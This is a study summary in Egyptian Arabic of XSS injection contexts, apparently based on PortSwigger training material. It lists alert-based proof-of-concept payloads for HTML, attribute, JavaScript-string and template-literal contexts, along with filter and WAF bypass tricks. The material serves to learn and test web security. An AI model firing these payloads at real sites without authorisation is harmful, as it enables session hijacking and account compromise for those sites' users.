# ملخص: سياقات Cross-Site Scripting (XSS Contexts)

اختيار الـ payload المناسب بيعتمد على حاجتين: **مكان** ظهور بيانات المهاجم في الـ response، و**نوع الفلترة/التشفير** اللي التطبيق بيطبقها عليها.

## 1. XSS بين تاجات HTML

احقن تاجات جديدة لتنفيذ JS:

```html
<script>alert(document.domain)</script>
<img src=1 onerror=alert(1)>
```

## 2. XSS في Attributes بتاعة تاجات HTML

**اكسر الـ tag بالكامل** (لو الأقواس المائلة `< >` مش متفلترة):

```html
"><script>alert(document.domain)</script>
```

**لو الأقواس متفلترة/متشفرة**، اقفل الـ attribute وضيف attribute جديد فيه event handler:

```html
" autofocus onfocus=alert(document.domain) x="
```

(`autofocus` بيشغّل `onfocus` تلقائيًا من غير تفاعل من المستخدم؛ `x="` بيصلح باقي الكود اللي بعده)

**Attributes قابلة للتنفيذ من غير ما تكسر حاجة** — زي `href` باستخدام بروتوكول `javascript:`:

```html
<a href="javascript:alert(document.domain)">
```

**حالة متقدمة:** لو الأقواس متشفرة لكن لسه ممكن تحقن attributes (حتى في تاجات مابتشغلش أحداث تلقائيًا زي `<link rel=canonical>`)، استخدم **access keys** + تفاعل من المستخدم (في Chrome) لتشغيل الكود. وفيه تقنية خاصة من PortSwigger للـ hidden input fields.

## 3. XSS جوه JavaScript

**أ) اقفل بلوك الـ `<script>` الحالي:**

```html
</script><img src=1 onerror=alert(document.domain)>
```

بيشتغل لأن الـ HTML parsing بيحصل قبل الـ JS parsing — كسر الـ script الأصلي ما بيمنعش الـ HTML الجديد من التنفيذ.

**ب) اكسر الـ string literal بتاع JS:**

```js
'-alert(document.domain)-'
';alert(document.domain)//
```

**ج) تخطي الـ backslash-escaping للـ quotes:** لو التطبيق بيعمل escape للـ `'` → `\'` لكن ناسي يعمل escape للـ backslash نفسها، ابعت backslash بتاعتك إنت علشان تلغي تأثير بتاعته:

- المدخل: `\';alert(document.domain)//`
- بيتحول لـ: `\\';alert(document.domain)//` → الـ `\\` بتتقرا كـ backslash حرفي، فالـ quote دلوقتي بتقفل الـ string صح

**د) تخطي فلترة الحروف/الـ WAF عن طريق استدعاء دوال من غير أقواس** باستخدام `throw` + exception handler:

```js
onerror=alert;throw 1
```

**هـ) استغلال الـ HTML-encoding جوه event-handler attributes:** بما إن المتصفح بيعمل HTML-decode لقيم الـ attributes قبل ما يفسر الـ JS اللي جواها، تقدر تستخدم HTML entities لتهريب حروف ممنوعة من فلاتر السيرفر:

```html
&apos;-alert(document.domain)-&apos;
```

(`&apos;` بتتفك لـ `'`، وتشتغل كـ string delimiter)

## 4. XSS في JavaScript Template Literals

الـ template literals بتستخدم backticks و`${...}` للتعبيرات المدمجة — مش محتاج تقفل الـ literal، بس احقن تعبير جديد:

```js
${alert(document.domain)}
```

## 5. Client-Side Template Injection

فريمووركات زي AngularJS بترندر التمبليتس ديناميكيًا. لو مدخلات المستخدم اتحطت جوه التمبليتس دي بشكل غير آمن، المهاجم يقدر يحقن تعبيرات تمبليت خبيثة علشان يحقق XSS (موضوع ده متغطي لوحده تحت "Client-side template injection").

---

**أهم نقطة:** دايمًا اربط اختيارك للـ payload بالسياق المحدد (نص HTML / attribute / JS string / template literal) **ونوع** التشفير أو الفلترة الملاحظة — نفس الـ payload الخام نادرًا ما يشتغل في كل الأماكن.
